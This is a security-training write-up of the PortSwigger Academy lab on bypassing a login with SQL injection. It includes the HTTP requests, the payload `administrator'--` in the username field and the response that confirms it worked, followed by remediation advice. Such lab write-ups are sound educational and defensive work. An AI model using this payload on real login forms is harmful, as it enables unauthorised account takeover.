# SQL Injection — Authentication Bypass

## Training Environment

- **Platform:** PortSwigger Web Security Academy
- **Lab:** SQL injection vulnerability allowing login bypass
- **Difficulty:** Apprentice
- **Category:** SQL Injection
- **Vulnerability:** SQL Injection / Authentication Bypass
- **Status:** Solved

**Lab URL:** https://portswigger.net/web-security/sql-injection/lab-login-bypass

**CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` — **9.1 Critical**

**Evidence:** [request](../evidence/lab-09-request.png)

> This report documents testing in an intentionally vulnerable training environment. It is not a real-world bug bounty finding.

---

## 1. Summary

The login form is vulnerable to SQL injection through the `username` parameter.

Injecting a comment sequence after the username causes the password check to be bypassed.

Supplying `administrator'--` as the username logs in as the administrator without knowing the password.

---

## 2. Steps to Reproduce

### Step 1: Capture the Login Request

Open the login page and capture the authentication request:

    POST /login HTTP/2
    Content-Type: application/x-www-form-urlencoded

    username=wiener&password=peter

### Step 2: Inject into the Username

Send the request to Burp Repeater and replace the username:

    POST /login HTTP/2
    Content-Type: application/x-www-form-urlencoded

    username=administrator'--&password=anything

### Step 3: Verify the Result

The application responds with a redirect to the administrator account:

    HTTP/2 302 Found
    Location: /my-account?id=administrator

The session is authenticated as the administrator and the lab is solved.

---

## 3. Expected Behavior

The username and password should be compared as data, and authentication should only succeed with valid credentials.

---

## 4. Observed Behavior

The injected `--` comments out the remainder of the SQL query, including the password check.

The query returns the administrator record regardless of the supplied password.

---

## 5. Security Impact

### Confirmed Impact

An attacker can authenticate as any user, including the administrator, without valid credentials.

### Potential Impact

Full account takeover and access to administrative functionality.

---

## 6. Root Cause

User input is concatenated into the authentication SQL query without parameterization.

---

## 7. Remediation

1. Use parameterized queries for authentication.
2. Hash and verify passwords with a strong algorithm.
3. Do not build SQL strings from user input.
4. Apply rate limiting and monitoring on login endpoints.

---

## 8. Tools Used

- Burp Suite Community Edition
- Burp Repeater
- Web Browser
- PortSwigger Web Security Academy

---

## 9. Key Takeaways

- SQL injection in a login form can bypass authentication entirely.
- A comment sequence (`--`) can remove the password check from the query.
- Parameterized queries prevent this class of vulnerability.
- Authentication logic must never rely on string concatenation.

---

## 10. References

- [PortSwigger: SQL Injection](https://portswigger.net/web-security/sql-injection)
- [OWASP: SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
